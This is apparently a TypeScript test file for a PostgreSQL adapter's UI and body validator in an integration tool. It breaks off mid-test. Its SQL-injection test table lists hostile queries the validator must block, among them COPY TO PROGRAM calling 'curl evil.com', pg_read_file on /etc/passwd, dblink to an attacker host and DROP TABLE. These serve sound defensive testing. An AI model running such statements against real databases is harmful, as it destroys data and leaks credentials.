// ═══════════════════════════════════════════════════════════════════
// lib/handshake/ui/adapters/postgres.test.ts — Fase 19.3
// ═══════════════════════════════════════════════════════════════════

import { describe, expect, it } from 'vitest';

// IMPORTANT: importing the adapter module registers it as a side effect.
import {
  POSTGRES_OPERATIONS_PER_RESOURCE,
  POSTGRES_RESOURCES,
  postgresLocators,
  postgresUIAdapter,
  validatePostgresBody,
} from './postgres';
import type {
  HandshakeDraft,
  PostgresColumnDescriptor,
  PostgresSchemaData,
  OutboundBinding,
} from '@/lib/handshake/types';
import { postgresHandshakeAdapter } from '@/lib/handshake/adapters/postgres';
import { getUIAdapter, tryGetUIAdapter } from './registry';

// ──────────────────────────────────────────────────────────────────
// Auto-registration
// ──────────────────────────────────────────────────────────────────

describe('postgresUIAdapter: auto-registration', () => {
  it('registers under service key "postgres" on import', () => {
    expect(tryGetUIAdapter('postgres')).toBe(postgresUIAdapter);
  });

  it('getUIAdapter returns same instance', () => {
    expect(getUIAdapter('postgres')).toBe(postgresUIAdapter);
  });

  it('displayName is "PostgreSQL"', () => {
    expect(postgresUIAdapter.displayName).toBe('PostgreSQL');
  });
});

// ──────────────────────────────────────────────────────────────────
// supportedResources / supportedOperations
// ──────────────────────────────────────────────────────────────────

describe('postgresUIAdapter: supported* introspection', () => {
  it('supportedResources returns [table, query]', () => {
    expect(postgresUIAdapter.supportedResources()).toEqual(['table', 'query']);
  });

  it('supportedOperations(table) → 3 ops', () => {
    expect(postgresUIAdapter.supportedOperations('table')).toEqual(['insert', 'update', 'select']);
  });

  it('supportedOperations(query) → 1 op', () => {
    expect(postgresUIAdapter.supportedOperations('query')).toEqual(['execute']);
  });

  it('supportedOperations for unknown resource returns []', () => {
    expect(postgresUIAdapter.supportedOperations('extension')).toEqual([]);
  });

  it('total ops = 4 (matches backend)', () => {
    let total = 0;
    for (const r of POSTGRES_RESOURCES) {
      total += (POSTGRES_OPERATIONS_PER_RESOURCE[r] ?? []).length;
    }
    expect(total).toBe(4);
  });
});

// ──────────────────────────────────────────────────────────────────
// actionProfile matrix
// ──────────────────────────────────────────────────────────────────

describe('postgresUIAdapter.actionProfile', () => {
  it('returns null for unknown resource', () => {
    expect(postgresUIAdapter.actionProfile('extension', 'install')).toBeNull();
  });

  it('returns null for unsupported ops (handshake-out: delete/upsert)', () => {
    expect(postgresUIAdapter.actionProfile('table', 'delete')).toBeNull();
    expect(postgresUIAdapter.actionProfile('table', 'upsert')).toBeNull();
    expect(postgresUIAdapter.actionProfile('table', 'merge')).toBeNull();
    expect(postgresUIAdapter.actionProfile('query', 'create')).toBeNull();
  });

  it('table:insert → reciprocal + externalId', () => {
    const p = postgresUIAdapter.actionProfile('table', 'insert');
    expect(p).toMatchObject({
      service: 'postgres', resource: 'table', operation: 'insert',
      contract: 'reciprocal',
      needsIdentity: false, identityKind: 'externalId',
      hasOutbound: true, hasInbound: true, batchInbound: false,
    });
    expect(p?.staticResponseFields).toContain('_externalId');
    expect(p?.staticResponseFields).toContain('_rowsAffected');
  });

  it('table:update → outbound + needsIdentity', () => {
    const p = postgresUIAdapter.actionProfile('table', 'update');
    expect(p).toMatchObject({
      contract: 'outbound',
      needsIdentity: true, identityKind: 'externalId',
      hasOutbound: true, hasInbound: false,
    });
    expect(p?.staticResponseFields).toContain('_rowsAffected');
  });

  it('table:select → inbound batch insertOnly', () => {
    const p = postgresUIAdapter.actionProfile('table', 'select');
    expect(p).toMatchObject({
      contract: 'inbound',
      needsIdentity: false, identityKind: 'insertOnly',
      hasOutbound: false, hasInbound: true, batchInbound: true,
    });
  });

  it('query:execute → inbound batch insertOnly', () => {
    const p = postgresUIAdapter.actionProfile('query', 'execute');
    expect(p).toMatchObject({
      contract: 'inbound',
      needsIdentity: false, identityKind: 'insertOnly',
      hasOutbound: true, hasInbound: true, batchInbound: true,
    });
  });
});

// ──────────────────────────────────────────────────────────────────
// Backend ↔ UI parity
// ──────────────────────────────────────────────────────────────────

describe('UI ↔ backend parity', () => {
  it('every UI profile matches backend actionProfile', () => {
    for (const resource of POSTGRES_RESOURCES) {
      for (const op of POSTGRES_OPERATIONS_PER_RESOURCE[resource] ?? []) {
        const ui = postgresUIAdapter.actionProfile(resource, op);
        const be = postgresHandshakeAdapter.actionProfile(resource, op);
        expect(ui).toBeTruthy();
        expect(ui!.contract).toBe(be.contract);
        expect(ui!.identityKind).toBe(be.identityKind);
        expect(ui!.hasOutbound).toBe(be.hasOutbound);
        expect(ui!.hasInbound).toBe(be.hasInbound);
        expect(ui!.batchInbound).toBe(be.batchInbound);
      }
    }
  });
});

// ──────────────────────────────────────────────────────────────────
// Locators — 3-level chain database → schema → table
// ──────────────────────────────────────────────────────────────────

describe('postgresLocators', () => {
  it('exports 3 locators with correct parent chain', () => {
    expect(postgresLocators).toHaveLength(3);
    expect(postgresLocators[0]!.id).toBe('database');
    expect(postgresLocators[1]!.id).toBe('schema');
    expect(postgresLocators[2]!.id).toBe('table');
  });

  it('database is root locator', () => {
    expect(postgresLocators[0]!.parentLocatorId).toBeUndefined();
  });

  it('schema parent = database', () => {
    expect(postgresLocators[1]!.parentLocatorId).toBe('database');
  });

  it('table parent = schema', () => {
    expect(postgresLocators[2]!.parentLocatorId).toBe('schema');
  });

  it('database.buildFetchUrl encodes credentialId', () => {
    const url = postgresLocators[0]!.buildFetchUrl({
      credentialId: 'cred/special',
      parentValues: {},
    });
    expect(url).toBe('/api/services/postgres/databases?credentialId=cred%2Fspecial');
  });

  it('schema.buildFetchUrl returns null without database', () => {
    const url = postgresLocators[1]!.buildFetchUrl({
      credentialId: 'abc',
      parentValues: {},
    });
    expect(url).toBeNull();
  });

  it('schema.buildFetchUrl includes database when parent set', () => {
    const url = postgresLocators[1]!.buildFetchUrl({
      credentialId: 'abc',
      parentValues: { database: 'app_db' },
    });
    expect(url).toBe('/api/services/postgres/schemas?credentialId=abc&database=app_db');
  });

  it('table.buildFetchUrl returns null without database OR schema', () => {
    expect(postgresLocators[2]!.buildFetchUrl({
      credentialId: 'abc', parentValues: {},
    })).toBeNull();
    expect(postgresLocators[2]!.buildFetchUrl({
      credentialId: 'abc', parentValues: { database: 'app_db' },
    })).toBeNull();
    expect(postgresLocators[2]!.buildFetchUrl({
      credentialId: 'abc', parentValues: { schema: 'public' },
    })).toBeNull();
  });

  it('table.buildFetchUrl includes database + schema when both parents set', () => {
    const url = postgresLocators[2]!.buildFetchUrl({
      credentialId: 'abc',
      parentValues: { database: 'app_db', schema: 'public' },
    });
    expect(url).toBe('/api/services/postgres/tables?credentialId=abc&database=app_db&schema=public');
  });

  it('database.parseResponse with encoding hint when not UTF8', () => {
    const opts = postgresLocators[0]!.parseResponse({
      success: true,
      databases: [
        { name: 'app_db',    encoding: 'UTF8' },
        { name: 'legacy_db', encoding: 'LATIN1' },
      ],
    });
    expect(opts).toHaveLength(2);
    expect(opts[0]!.label).toBe('app_db');
    expect(opts[1]!.label).toBe('legacy_db · LATIN1');
  });

  it('schema.parseResponse marks "public" as default', () => {
    const opts = postgresLocators[1]!.parseResponse({
      success: true,
      schemas: [
        { name: 'public' },
        { name: 'analytics' },
      ],
    });
    expect(opts[0]!.label).toBe('public (default)');
    expect(opts[1]!.label).toBe('analytics');
  });

  it('table.parseResponse appends "view" / "matview" hints', () => {
    const opts = postgresLocators[2]!.parseResponse({
      success: true,
      tables: [
        { name: 'customers',  schema: 'public', database: 'app_db', tableType: 'BASE TABLE',        estimatedRows: 1000 },
        { name: 'v_report',   schema: 'public', database: 'app_db', tableType: 'VIEW' },
        { name: 'mv_summary', schema: 'public', database: 'app_db', tableType: 'MATERIALIZED VIEW' },
      ],
    });
    expect(opts[0]!.label).toBe('customers · ~1.0K rows');
    expect(opts[1]!.label).toBe('v_report · view');
    expect(opts[2]!.label).toBe('mv_summary · matview');
  });

  it('table.parseResponse formats large row counts with M suffix', () => {
    const opts = postgresLocators[2]!.parseResponse({
      success: true,
      tables: [
        { name: 'large_fact', schema: 'public', database: 'app_db', tableType: 'BASE TABLE', estimatedRows: 12_500_000 },
        { name: 'tiny',       schema: 'public', database: 'app_db', tableType: 'BASE TABLE', estimatedRows: 5 },
      ],
    });
    expect(opts[0]!.label).toBe('large_fact · ~12.5M rows');
    expect(opts[1]!.label).toBe('tiny · ~5 rows');
  });

  it('parseResponse throws on success=false', () => {
    expect(() =>
      postgresLocators[0]!.parseResponse({ success: false, error: '28000: invalid creds' }),
    ).toThrow(/28000/);
  });

  it('parseResponse throws on missing list', () => {
    expect(() =>
      postgresLocators[0]!.parseResponse({ success: true }),
    ).toThrow(/missing 'databases' array/);
  });
});

// ──────────────────────────────────────────────────────────────────
// validateBody — fixtures
// ──────────────────────────────────────────────────────────────────

function makeColumn(over: Partial<PostgresColumnDescriptor>): PostgresColumnDescriptor {
  const dataType = over.dataType ?? 'varchar';
  return {
    name:            over.name ?? 'X',
    ordinalPosition: over.ordinalPosition ?? 1,
    dataType,
    nativeType:      over.nativeType ?? `postgres:${dataType}`,
    rawDataType:     over.rawDataType ?? dataType,
    udtName:         over.udtName ?? dataType,
    nullable:        over.nullable ?? false,
    isIdentity:      over.isIdentity ?? false,
    isSerial:        over.isSerial ?? false,
    isPrimaryKey:    over.isPrimaryKey ?? false,
    ...over,
  };
}

function makeBinding(over: Partial<OutboundBinding>): OutboundBinding {
  return {
    id:                over.id ?? 'b1',
    handshakeId:       over.handshakeId ?? 'h1',
    serviceField:      over.serviceField ?? 'email',
    serviceNativeType: over.serviceNativeType ?? 'postgres:varchar',
    required:          over.required ?? false,
    source:            over.source ?? { kind: 'property', otProperty: 'email' },
    sortOrder:         over.sortOrder ?? 0,
  };
}

function makeDraft(over: Partial<HandshakeDraft> & {
  schemaData?: Partial<PostgresSchemaData>;
}): HandshakeDraft {
  const schemaData: PostgresSchemaData = {
    resource: over.schemaData?.resource ?? over.resource ?? 'table',
    database: over.schemaData?.database ?? 'app_db',
    schema:   over.schemaData?.schema ?? 'public',
    table:    over.schemaData?.table ?? {
      name: 'users', schema: 'public', database: 'app_db', tableType: 'BASE TABLE',
    },
    columns: over.schemaData?.columns ?? [],
    primaryKey: over.schemaData?.primaryKey ?? ['id'],
    ...(over.schemaData?.identityColumn !== undefined
      ? { identityColumn: over.schemaData.identityColumn }
      : { identityColumn: 'id' }),
  };
  return {
    service:               'postgres',
    resource:              over.resource ?? 'table',
    operation:             over.operation ?? 'insert',
    contract:              over.contract ?? 'reciprocal',
    identity:              over.identity ?? { kind: 'externalId', value: 'placeholder', serviceField: 'id' },
    outbound:              over.outbound ?? [],
    inbound:               over.inbound ?? [],
    serviceSchemaSnapshot: {
      service: 'postgres',
      version: 'postgres15+',
      discoveredAt: new Date().toISOString(),
      serviceData: schemaData,
    },
  } as unknown as HandshakeDraft;
}

// ──────────────────────────────────────────────────────────────────
// Rule 1: identity for update
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 1: identity for update', () => {
  it('flags table:update without externalId identity', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'insertOnly' } as any,
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'invalid_identity'
      && i.message.includes('table:update requires externalId'))).toBe(true);
  });

  it('does NOT flag table:insert (identity captured from RETURNING)', () => {
    const draft = makeDraft({
      operation: 'insert',
      identity: { kind: 'none' } as any,
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'invalid_identity')).toBe(false);
  });

  it('does NOT flag table:select / query:execute (insertOnly batch)', () => {
    const draftSel = makeDraft({
      resource: 'table', operation: 'select',
      identity: { kind: 'insertOnly' } as any,
    });
    expect(validatePostgresBody(draftSel).some((i) => i.code === 'invalid_identity')).toBe(false);

    const draftExec = makeDraft({
      resource: 'query', operation: 'execute',
      identity: { kind: 'insertOnly' } as any,
      schemaData: { resource: 'query', table: undefined, columns: [], primaryKey: undefined } as any,
    });
    expect(validatePostgresBody(draftExec).some((i) => i.code === 'invalid_identity')).toBe(false);
  });

  it('passes when table:update has externalId identity', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '42', serviceField: 'id' } as any,
      schemaData: { columns: [makeColumn({ name: 'id', isPrimaryKey: true })] },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'invalid_identity')).toBe(false);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 2: IDENTITY/SERIAL column rejection
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 2: IDENTITY/SERIAL rejection', () => {
  it('flags binding to IDENTITY column in insert (PG 10+)', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [
          makeColumn({ name: 'id', dataType: 'integer', isIdentity: true, isSerial: false, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [
        makeBinding({ serviceField: 'id', serviceNativeType: 'postgres:integer' }),
        makeBinding({ serviceField: 'email' }),
      ],
    });
    const issues = validatePostgresBody(draft);
    const errs = issues.filter((i) => i.severity === 'error' && i.message.includes('IDENTITY column'));
    expect(errs).toHaveLength(1);
    expect(errs[0]!.message).toMatch(/RETURNING/);
    expect(errs[0]!.message).toMatch(/Path A/);
  });

  it('flags binding to SERIAL column in insert (legacy)', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [
          makeColumn({ name: 'id', dataType: 'integer', isIdentity: true, isSerial: true, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [
        makeBinding({ serviceField: 'id', serviceNativeType: 'postgres:integer' }),
        makeBinding({ serviceField: 'email' }),
      ],
    });
    const issues = validatePostgresBody(draft);
    const errs = issues.filter((i) => i.severity === 'error' && i.message.includes('SERIAL column'));
    expect(errs).toHaveLength(1);
    expect(errs[0]!.message).toMatch(/RETURNING/);
  });

  it('does NOT flag IDENTITY in update (writes valid via SET)', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '1', serviceField: 'id' } as any,
      schemaData: {
        columns: [
          makeColumn({ name: 'id', isIdentity: true, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'id', serviceNativeType: 'postgres:integer' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('IDENTITY column') || i.message.includes('SERIAL column'))).toBe(false);
  });

  it('does NOT flag non-IDENTITY non-SERIAL columns', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: { columns: [makeColumn({ name: 'email', isIdentity: false, isSerial: false })] },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('IDENTITY') || i.message.includes('SERIAL'))).toBe(false);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 3: drift detection
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 3: drift detection', () => {
  it('warns on outbound binding to unknown column', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [makeBinding({ serviceField: 'GhostColumn' })],
    });
    const issues = validatePostgresBody(draft);
    const drift = issues.filter((i) => i.code === 'unknown_service_field');
    expect(drift).toHaveLength(1);
    expect(drift[0]!.severity).toBe('warning');
    expect(drift[0]!.message).toMatch(/GhostColumn/);
    expect(drift[0]!.message).toMatch(/case for quoted identifiers/);
  });

  it('does NOT warn for system request params', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [
        makeBinding({ serviceField: 'database',         serviceNativeType: 'postgres:database' }),
        makeBinding({ serviceField: 'schema',           serviceNativeType: 'postgres:schema' }),
        makeBinding({ serviceField: 'table',            serviceNativeType: 'postgres:table' }),
        makeBinding({ serviceField: 'limit',            serviceNativeType: 'postgres:limit' }),
        makeBinding({ serviceField: 'cursor',           serviceNativeType: 'postgres:cursor' }),
        makeBinding({ serviceField: 'identityColumn',   serviceNativeType: 'postgres:varchar' }),
        makeBinding({ serviceField: 'returningColumn',  serviceNativeType: 'postgres:varchar' }),
      ],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'unknown_service_field')).toBe(false);
  });

  it('skips drift detection for query:execute (no columns)', () => {
    const draft = makeDraft({
      resource: 'query', operation: 'execute',
      identity: { kind: 'insertOnly' } as any,
      schemaData: { resource: 'query', table: undefined, columns: [], primaryKey: undefined } as any,
      outbound: [makeBinding({ serviceField: 'anyValue' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'unknown_service_field')).toBe(false);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 4: SQL injection lint (CRITICAL — multi-statement defense)
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 4: SQL injection lint', () => {
  function makeQueryDraft(querySql: string): HandshakeDraft {
    return makeDraft({
      resource: 'query', operation: 'execute',
      identity: { kind: 'insertOnly' } as any,
      schemaData: { resource: 'query', table: undefined, columns: [], primaryKey: undefined } as any,
      outbound: [makeBinding({
        serviceField: 'query', serviceNativeType: 'postgres:query',
        source: { kind: 'static', value: querySql } as any,
      })],
    });
  }

  it('passes plain SELECT', () => {
    expect(validatePostgresBody(makeQueryDraft('SELECT * FROM users'))).toEqual([]);
  });

  it('passes parametrized SELECT with $N', () => {
    expect(validatePostgresBody(makeQueryDraft('SELECT id FROM users WHERE active = $1'))).toEqual([]);
  });

  it.each([
    ['DROP TABLE users',                                 'DROP'],
    ['TRUNCATE orders',                                  'TRUNCATE'],
    ['CREATE TABLE t (id integer)',                      'CREATE'],
    ['ALTER TABLE x ADD col int',                        'ALTER'],
    ['CREATE EXTENSION plpython3u',                      'CREATE EXTENSION'],
    ["COPY t FROM PROGRAM 'whoami'",                      'COPY FROM PROGRAM'],
    ["COPY t TO PROGRAM 'curl evil.com'",                 'COPY TO PROGRAM'],
    ["COPY t FROM '/etc/passwd'",                         'COPY FROM file'],
    ['DO $$ BEGIN END $$',                               'DO anonymous'],
    ["DO 'BEGIN END'",                                    'DO with single-quote'],
    ["EXECUTE 'SELECT 1'",                                'EXECUTE dynamic SQL'],
    ["SELECT pg_read_file('/etc/passwd')",                'pg_read_file'],
    ['SELECT pg_sleep(60)',                               'pg_sleep'],
    ['SELECT pg_advisory_lock(1)',                        'pg_advisory_lock'],
    ['SELECT pg_terminate_backend(123)',                  'pg_terminate_backend'],
    ['SELECT lo_import(\'/tmp/x\')',                      'lo_*'],
    ['SELECT * FROM dblink(\'host=evil\', \'SELECT 1\')',  'dblink'],
    ['CREATE FOREIGN TABLE ft (id int) SERVER s',         'CREATE FOREIGN TABLE'],
    ['GRANT SELECT ON t TO public',                       'GRANT'],
    ['REVOKE SELECT ON t FROM public',                    'REVOKE'],
    ['SET ROLE postgres',                                 'SET ROLE'],
    ['CREATE USER attacker WITH PASSWORD \'pass\'',       'PASSWORD literal'],
    ['CREATE INDEX CONCURRENTLY idx_x ON t (col)',        'INDEX CONCURRENTLY'],
    ['ALTER SYSTEM SET shared_buffers = \'1GB\'',          'ALTER SYSTEM'],
    ['LOCK TABLE users IN EXCLUSIVE MODE',                'LOCK TABLE'],
    ['VACUUM FULL users',                                 'VACUUM FULL'],
    ['SELECT * FROM pg_authid',                           'pg_authid'],
  ])('flags Postgres-specific: %s', (sql) => {
    const issues = validatePostgresBody(makeQueryDraft(sql));
    expect(issues.some((i) => i.severity === 'error' && i.message.includes('blocked'))).toBe(true);
  });

  it('flags `--` line comment', () => {
    const issues = validatePostgresBody(makeQueryDraft('SELECT * FROM x -- evil'));
    expect(issues.some((i) => i.message.includes('comment markers'))).toBe(true);
  });

  it('flags `/* */` block comment', () => {
    const issues = validatePostgresBody(makeQueryDraft('SELECT /* x */ 1'));
    expect(issues.some((i) => i.message.includes('comment markers'))).toBe(true);
  });

  it('does NOT flag `#` (Postgres no tiene `#` line comment — solo MySQL)', () => {
    const issues = validatePostgresBody(makeQueryDraft("SELECT * FROM t WHERE col = 'x#y'"));
    expect(issues.some((i) => i.message.includes('comment markers'))).toBe(false);
  });

  it('flags mid-query semicolon (CRITICAL — multi-statement defense)', () => {
    const issues = validatePostgresBody(makeQueryDraft('SELECT 1; SELECT 2'));
    expect(issues.some((i) => i.message.includes('separator'))).toBe(true);
  });

  it('does NOT flag `;` inside single-quoted literal', () => {
    const issues = validatePostgresBody(makeQueryDraft("SELECT * FROM notes WHERE body = 'a;b'"));
    expect(issues.some((i) => i.message.includes('separator'))).toBe(false);
  });

  it('does NOT flag `;` inside dollar-quoted literal $$tag$$', () => {
    const issues = validatePostgresBody(makeQueryDraft("SELECT $$ a;b $$"));
    expect(issues.some((i) => i.message.includes('separator'))).toBe(false);
  });

  it('does NOT flag `;` inside escape-string E\'...\'', () => {
    const issues = validatePostgresBody(makeQueryDraft("SELECT E'a;b\\n'"));
    expect(issues.some((i) => i.message.includes('separator'))).toBe(false);
  });

  it('does NOT flag trailing semicolon', () => {
    expect(validatePostgresBody(makeQueryDraft('SELECT 1;'))).toEqual([]);
  });

  it('skips lint when query is dynamic (property binding)', () => {
    const draft = makeDraft({
      resource: 'query', operation: 'execute',
      identity: { kind: 'insertOnly' } as any,
      schemaData: { resource: 'query', table: undefined, columns: [], primaryKey: undefined } as any,
      outbound: [makeBinding({
        serviceField: 'query', serviceNativeType: 'postgres:query',
        source: { kind: 'property', otProperty: 'queryFromOt' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.filter((i) => i.message.includes('blocked'))).toHaveLength(0);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 5: ENUM value validation
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 5: ENUM value validation', () => {
  it('warns when static value not in allowed enumValues', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [makeColumn({
          name: 'mood', dataType: 'enum', nativeType: 'postgres:enum',
          udtName: 'mood_enum',
          enumValues: ['happy', 'sad', 'ok'],
        })],
      },
      outbound: [makeBinding({
        serviceField: 'mood', serviceNativeType: 'postgres:enum',
        source: { kind: 'static', value: 'unknown' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    const enumIssues = issues.filter((i) => i.message.includes('not in allowed'));
    expect(enumIssues).toHaveLength(1);
    expect(enumIssues[0]!.severity).toBe('warning');
    expect(enumIssues[0]!.message).toMatch(/happy, sad, ok/);
    expect(enumIssues[0]!.message).toMatch(/invalid input value for enum/);
  });

  it('passes when static value matches allowed values', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [makeColumn({
          name: 'mood', dataType: 'enum', nativeType: 'postgres:enum',
          enumValues: ['happy', 'sad'],
        })],
      },
      outbound: [makeBinding({
        serviceField: 'mood', serviceNativeType: 'postgres:enum',
        source: { kind: 'static', value: 'happy' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('not in allowed'))).toBe(false);
  });

  it('skips validation when source is dynamic', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [makeColumn({
          name: 'mood', dataType: 'enum', nativeType: 'postgres:enum',
          enumValues: ['a', 'b'],
        })],
      },
      outbound: [makeBinding({
        serviceField: 'mood', serviceNativeType: 'postgres:enum',
        source: { kind: 'property', otProperty: 'mood' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('not in allowed'))).toBe(false);
  });

  it('skips validation when enumValues not populated', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [makeColumn({
          name: 'mood', dataType: 'enum', nativeType: 'postgres:enum',
          // enumValues: undefined
        })],
      },
      outbound: [makeBinding({
        serviceField: 'mood', serviceNativeType: 'postgres:enum',
        source: { kind: 'static', value: 'whatever' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('not in allowed'))).toBe(false);
  });

  it('truncates preview when enumValues exceed 5', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [makeColumn({
          name: 'state', dataType: 'enum', nativeType: 'postgres:enum',
          enumValues: ['A', 'B', 'C', 'D', 'E', 'F', 'G'],
        })],
      },
      outbound: [makeBinding({
        serviceField: 'state', serviceNativeType: 'postgres:enum',
        source: { kind: 'static', value: 'Z' } as any,
      })],
    });
    const issues = validatePostgresBody(draft);
    const enumIssue = issues.find((i) => i.message.includes('not in allowed'))!;
    expect(enumIssue.message).toMatch(/A, B, C, D, E, …/);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 6: empty bindings warning (insert)
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 6: empty bindings warning', () => {
  it('warns on table:insert with no data bindings', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'missing_required_outbound')).toBe(true);
  });

  it('does NOT warn when at least one non-IDENTITY/SERIAL binding present', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'missing_required_outbound')).toBe(false);
  });

  it('triggers warning when only IDENTITY column bound', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [
          makeColumn({ name: 'id', isIdentity: true, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'id', serviceNativeType: 'postgres:integer' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'missing_required_outbound')).toBe(true);
  });

  it('triggers warning when only SERIAL column bound', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [
          makeColumn({ name: 'id', isIdentity: true, isSerial: true, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'id', serviceNativeType: 'postgres:integer' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'missing_required_outbound')).toBe(true);
  });

  it('skips empty-bindings warning for non-insert ops', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '1', serviceField: 'id' } as any,
      schemaData: { columns: [makeColumn({ name: 'email' })] },
      outbound: [],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.code === 'missing_required_outbound')).toBe(false);
  });
});

// ──────────────────────────────────────────────────────────────────
// Rule 7: composite/missing PK detection (update)
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — Rule 7: composite/missing PK', () => {
  it('flags composite PK', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '1', serviceField: 'order_id' } as any,
      schemaData: {
        primaryKey: ['order_id', 'line_no'],
        columns: [
          makeColumn({ name: 'order_id', isPrimaryKey: true }),
          makeColumn({ name: 'line_no',  isPrimaryKey: true }),
          makeColumn({ name: 'qty' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'qty' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('composite primary key'))).toBe(true);
  });

  it('flags missing PK', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '1', serviceField: 'x' } as any,
      schemaData: {
        primaryKey: [],
        columns: [makeColumn({ name: 'email' })],
      },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('no primary key'))).toBe(true);
  });

  it('passes when single-column PK', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '1', serviceField: 'id' } as any,
      schemaData: {
        primaryKey: ['id'],
        columns: [
          makeColumn({ name: 'id', isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) =>
      i.message.includes('composite primary key') ||
      i.message.includes('no primary key')
    )).toBe(false);
  });

  it('does NOT check PK for non-update ops', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        primaryKey: [],
        columns: [makeColumn({ name: 'email' })],
      },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues.some((i) => i.message.includes('primary key'))).toBe(false);
  });
});

// ──────────────────────────────────────────────────────────────────
// Sanity / opt-out
// ──────────────────────────────────────────────────────────────────

describe('validatePostgresBody — sanity', () => {
  it('returns [] for unknown operation', () => {
    const draft = makeDraft({ operation: 'futureFeature' });
    expect(validatePostgresBody(draft)).toEqual([]);
  });

  it('returns [] for ops on unknown resource', () => {
    const draft = makeDraft({ resource: 'extension', operation: 'install' });
    expect(validatePostgresBody(draft)).toEqual([]);
  });

  it('valid insert with bindings produces no issues', () => {
    const draft = makeDraft({
      operation: 'insert',
      schemaData: {
        columns: [
          makeColumn({ name: 'id', isIdentity: true, isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
      outbound: [makeBinding({ serviceField: 'email' })],
    });
    const issues = validatePostgresBody(draft);
    expect(issues).toEqual([]);
  });

  it('valid update with single-PK and externalId produces no issues', () => {
    const draft = makeDraft({
      operation: 'update',
      identity: { kind: 'externalId', value: '42', serviceField: 'id' } as any,
      schemaData: {
        primaryKey: ['id'],
        columns: [
          makeColumn({ name: 'id', isPrimaryKey: true }),
          makeColumn({ name: 'email' }),
        ],
      },
